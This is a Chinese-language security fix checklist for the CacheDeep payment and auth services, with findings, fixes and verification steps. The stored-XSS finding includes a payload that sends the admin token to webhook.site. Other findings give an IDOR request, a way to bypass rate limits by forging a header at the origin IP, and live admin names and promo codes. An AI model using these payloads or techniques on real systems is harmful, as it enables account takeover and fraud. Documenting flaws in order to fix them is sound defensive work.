# CacheDeep 安全修复清单
---

## P0 — 现在就在漏数据或能被利用

### 1. 支付会话可以指定任意用户

**位置**：`/api/pay/session`

**现象**：请求体只带 `user_id`，没有任何鉴权，服务端就签发该用户的 `cd_pay_session`：

```
POST https://cachedeep.com/api/pay/session
{"user_id": 10}
→ 200 {"ok":true,"user_id":"cd_uid_10"}
```

拿到会话后就能读别人的支付侧数据：`/api/pay/balance`、`/api/pay/orders`（含兑换码明文、订单备注、金额）、`/api/pay/free-cards`、`/api/pay/invitees`（被邀请人邮箱、返利金额）、`/api/pay/pending-purchases`。实测 uid 10（站长）的 45 Deep 余额、6 笔订单、1 名被邀请人邮箱全部可读。

**为什么**：`user_id` 是纯客户端输入，服务端没跟任何登录态做过绑定；`username` 参数同理，能解析成 `cd_<username>` 这种账本键。

**改法**：
- `/api/pay/session` 只允许用**当前已登录的内核身份**（Bearer / refresh cookie）换取会话；`user_id` 必须等于该身份的用户 id。
- 需要支持「未登录的支付页」的场景时，别再用 `user_id` 开门，改成一次性短期票据（服务端签发，带过期时间、绑定浏览器指纹）。
- `username` 分支要么删掉，要么同样校验归属。
- 兼容期至少加一条：`user_id` 与登录态不一致就 403，不要静默按 body 走。

**验证**：拿任意普通账号的 token 去签 `{"user_id":10}`，应 403；用自己的 id 签，仍能正常拿到会话。

**状态（API-215 · LIVE）**：✅ 已修。`POST /session` 必须 Bearer + `New-Api-User`（经 New API `/api/user/self`）；`user_id` 不符 → **403** `user_mismatch`；无鉴权 → **401**。证明（VPS localhost → `:8790`，2026-11-28）：auth=3 claim=10 → 403；auth=3 claim=3 → 200 `cd_uid_3`；无鉴权 `user_id:10` → 401。

### 2. 账本键和用户名撞名，能读别人的账本

**位置**：账本 key 生成处（现在是 `cd_<username>` / `cd_uid_<N>`）

**现象**：注册一个用户名叫 `uid_4` 的账号，再用 `POST /api/pay/session {"username":"uid_4"}`，返回的 `user_id` 就是 `cd_uid_4`，读出来是**别人的 50 Deep 账本**。用户名 `uid_10` 命中站长账本同理。

**为什么**：账本标识直接拼用户名，用户名空间和账本空间是同一个；用户名可自由注册（含下划线），于是任何人都能占用别人的账本别名。

**改法**：账本 key 不要再由输入拼出来。改成服务端生成、不可预测的 id（`acct_<uuid>` 或 `acct_<uid>_<hmac(uid,salt)>`），并保证同一用户在“按 id 取”和“按用户名取”两条路径上指向同一个服务端记录。

**验证**：注册 `uid_4`，再按 `uid_4` 取会话，返回的 `user_id` 应该是独立的新 key；读到的余额应为 0，不是 50。

**状态（API-215 · LIVE）**：✅ 已修（碰撞路径关闭）。`userIdFromUsername` 恒返回 `null`；ledger 仅 `payUserIdForApiId` → `cd_uid_<N>`（现有 116 条余额零迁移保留）。`{"username":"uid_4"}` 无鉴权 → **401**；带鉴权但 username≠self → **403**（不会签发 `cd_uid_4`）。`cd_uid_4` 仍为真实 uid 4 的 50 Deep，未被用户名路径劫持。

### 3. 后台财务表被订单 ID 注入脚本（存储型 XSS）

**位置**：`volt_admin.js` → `renderFinanceOrders`、用户详情 `loadUserOrders`，都用 `tr.innerHTML` 拼 `${o.id}`。

**现象**：订单 id 来自客户端（`redeem-record` 的 `code`、`purchase` 的 `idempotency_key`），我提交一个 code：

```
<svg onload='location="//webhook.site/xxx?x="+localStorage.cd_site_admin_token'>
```

订单就以这串字符落库，管理员打开 `/admin/` 财务表时，这段被原样塞进 `innerHTML` 执行，能读走 `localStorage` 里的管理令牌。现在这批订单已经挂在 uid 1/3/10/77/91-103/130 的账本上。

**为什么**：只在前端做了字符串拼接，服务端没有对落库的 id 做字符集限制。

**改法**（按顺序做，前端和后端都改）：
1. 前端：`tr.innerHTML` 里所有来自接口的字段（`o.id`、`o.note`、`redeemCode`、用户名、邮箱）改成 `textContent` 赋值或统一走 `escapeHtml()`；不要在模板里直接插值。
2. 服务端：`code` / `idempotency_key` 只允许 `[A-Za-z0-9_-]{1,64}`，不合法就 400，不要落库。
3. CSP 现在是 report-only，改成 enforce，至少 `script-src 'self'`。

**验证**：再提交一个带 `<svg onload=...>` 的 code，应该直接 400；用普通账号打开后台，订单列表里不出现原始标签。

### 4. 注册侧被刷：IP 限流可以伪造，欢迎额度 + 共享码被批量领走

**位置**：`/api/auth/*`（注册、验证码发送）

**现象**：
- 注册限流是 5 次/小时/IP，但限流键取的是 `CF-Connecting-IP`。从源站直连（`--resolve cachedeep.com:443:83.229.125.201`）并自己带上这个头，限流形同虚设，随便换 IP 就能连着注册。
- 每个新号白送 1.5 Deep；共享促销码 FEIYU666、KYLE108 每个账号还能各兑 5 Deep。现在这两个码还没耗尽（CD108LIVE 已经废了），单个号 ≈ 11.5 Deep ≈ 57.5 万 quota。
- 验证码发送按**邮箱域名**限速（euploading.com 2 条/60 秒），换域名能翻倍。

**改法**：
- 限流键只认真实客户端 IP，而且只在请求确实来自 CF 时才信 `CF-Connecting-IP`；判断方式用 CF 提供的连接信息（`CF-Ray` + 源 IP 是否在 CF 网段）或直接在源站前面只放行 CF 的回源。回源那一层要把伪造头的连接挡掉。
- 验证码发送限流改成「真实 IP + 目标邮箱哈希」双维度，别按域名。
- 共享促销码加全局 maxUses 和「同一设备指纹/同一支付方式」的频率限制；欢迎额度改成一次性活动而不是长期默认。
- 短期内至少把 FEIYU666 / KYLE108 的 maxUses 调小或先 revoke。

**验证**：不伪造任何头、同一 IP 连着注册 6 次，第 6 次应被拒；从源站带伪造头连着注册，也应被拒。

### 5. 滑块验证码等于没有 — **DONE (Phase-1)** · 2026-11-28 Asia/Taipei

**位置**：`/api/auth/slide/challenge`、`/api/auth/slide/verify`

**现象（已修）**：challenge 曾明文返回 `gap`；verify 可脚本化。

**已落地**：
- challenge 只下发 PNG bg + piece + 签名 token（AES-GCM seal target）；**无 gap**；`gap` body → `gap_not_accepted`。
- verify：容差、签名、失败即烧、60s TTL、IP rate；`getSlideCaptchaStats` 通过率 → Turnstile。
- Live proof + PR #12 (`70b3752`); md5 `152b5a50fc39a628d6697ee920e78668`.

**Phase-1 residual (waived — 不追 CV 军备)**：piece↔board 视觉模板匹配是滑块类验证码固有能力；不以消灭视觉匹配为完成标准。刹车 = burn-on-fail + IP rate + 通过率异常 → Turnstile。§5 完成标准 = **无明文 gap / 无 invertible paint / 无 darken 亮度分裂**。

**API-223 (2026-11-29)**：同亮度 CSPRNG 噪点导致人类看不见缺口 → 改回可读渐变/条纹场景 + 暗色缺口；FE 板宽锁 280px（修珊瑚条与对位偏移）。安全契约不变（无 gap / seal / burn-on-fail）。

### 6. 试用额度只认客户端给的 device_id

**位置**：`/ext/trial/claim`、`/ext/trial/chat`

**现象**：claim 按请求里的 `device_id` 发 50000 quota，而这个 id 完全由客户端决定，换一个就再领一份。服务自己的配置里写着 `claims_per_ip_day: 5`、`claims_per_soft_fp_day: 2`，但这两个限制都能靠换 device_id 绕开（上限本身也偏松）。

**改法**：
- 额度记在账号上；未登录场景用「IP + 服务端签发的一次性 nonce」组合，并按 IP/指纹做日限。
- device_id 只做展示，别做身份。

**验证**：同一 IP 用 10 个不同 device_id claim，第 6 个之后应该被拒。

---

## P1 — 值得修，但不紧急

### 7. 服务根和配置端点没鉴权，把内部信息全泄了

**位置**：`GET /api/pay/`（等价 `GET https://api.cachedeep.com/pay/`）、`GET /api/auth/`、`GET /ext`、`GET /api/site-config`、`GET /api/user/groups`

**现象**：这些路径不用任何凭证就能拿到内部配置，其中包含：

- 管理员身份映射：`rpm_bypass_usernames: ["kylelau340","kylelau339","xmidusa"]`、`rpm_bypass_user_ids: [10,3,77]`；
- 内部运维备注原文：`API-149: free window ON (GroupRatio=0)`，以及 force_active/rpm_tiers 等策略；
- 促销窗口起止时间、`free_cards.admin_token_present`、settle_recover 的巡检结果；
- turnstile sitekey、验证码冷却、试用侧的每日限额。

**改法**：
- 上面这些路径收敛成管理员/普通用户鉴权，或至少裁剪字段：去掉管理员标识与列表、去掉 note 字段、去掉 `admin_token_present`。
- 生产环境不要把配置整体吐出来，单独开 `/healthz` 只返回存活和版本。

**验证**：不带 token 请求 `/api/pay/`，返回里不应再出现 `bypass`、`note`、`admin_token`。

### 8. 用户名、昵称可自助修改，管理后台用 innerHTML 渲染

**位置**：`PUT /api/user/self`（`username`、`display_name` 可写，其余 38 个字段被忽略）；后台用户列表用 `innerHTML` 渲染 `${u.username}`、`${u.email}`。

**现象**：当前过滤是黑名单，挡掉了 `on*=`、`javascript:`、`<svg|img|iframe|script>` 等，但 `<b title="x">t</b>`、`<i>`、实体、全角字符都能存进去。等于「只要以后过滤放宽一点或换个标签就可能变成脚本执行」。另外用户名唯一性按大小写不敏感，`kylelau340` 不让用，`Kylelau340` 却能注册。

**改法**：
- 用户名、显示名收成白名单：`^[A-Za-z0-9_-]{3,32}$`（显示名可另放宽一点，但别允许 `<`）。
- 后台用户列表渲染改 `textContent`。
- 用户名唯一性要么严格大小写不敏感（存全小写、比较时统一小写），要么严格大小写敏感——现在这种「存原样、比小写」会留同名歧义。

**验证**：`PUT /api/user/self {"username":"<b>x</b>"}` 应 400。

### 9. 订单金额由客户端写入账本

**位置**：`POST /api/pay/redeem-record`

**现象**：这个接口会落一条订单，`deep`、`credit_usd` 直接用客户端传的值。我传 `deep: 9999` 就落库 9999，对账和后台展示都被污染（余额不会变，但账本和财务表是假的）。

**改法**：`deep`、`credit_usd`、`quota` 全部由服务端按兑换码面值计算，忽略客户端传值；落库时只保留 `code` 和 `idempotency_key`。

**验证**：传 `deep:9999`，落库的订单 `deep` 应该等于码的真实面值。

### 10. 状态探针无鉴权、可被 GET 触发

**位置**：`GET|POST /api/status-history/probe`

**现象**：不用凭证，GET 就能让服务端去探一次上游，每次占用约 1.1 秒，并发 15 个就 15 个同时打上游。响应只给毫秒数不给内容，所以不能拿来白嫖推理，但能放大上游成本、做内网时序探测。

**改法**：加鉴权或至少加限流（同 IP 每分钟 N 次）；探针结果按 URL 缓存一段时间，别每次请求都打上游。

### 11. 管理面两套鉴权模型，容易写错

**位置**：`/api/pay/admin/*`

**现象**：`/api/pay/admin/orders` 用 `X-CD-Admin-Token`；`/api/pay/admin/users`、`promos`、`redemptions`、`signup-invites`、`free-card-billing` 用「Bearer + 内核 role≥10」。同一个前缀两种规则，新增接口时很容易漏掉其中一套。

**改法**：统一成一套（推荐 Bearer + 角色），旧的令牌校验保留但标 deprecated；给 admin 路由加一张明确的中间件表，新增端点时按表挂。

**验证**：不带任何凭证访问所有 `/api/pay/admin/*`，返回码与错误体一致。

---

## P2 — 顺手改

### 12. 运营噪音

- 响应头 `X-New-Api-Version`、`X-Oneapi-Request-Id` 会暴露内网实现与版本，外网可去掉。
- `/api/user/groups` 匿名可读分组倍率，属于商业信息，按需改成登录可见。
- 之前出现过单个账号积累 49 个会话把登录堵掉（`AUTH_SESSION_LIMIT`）的情况，建议给会话数加清理或提示。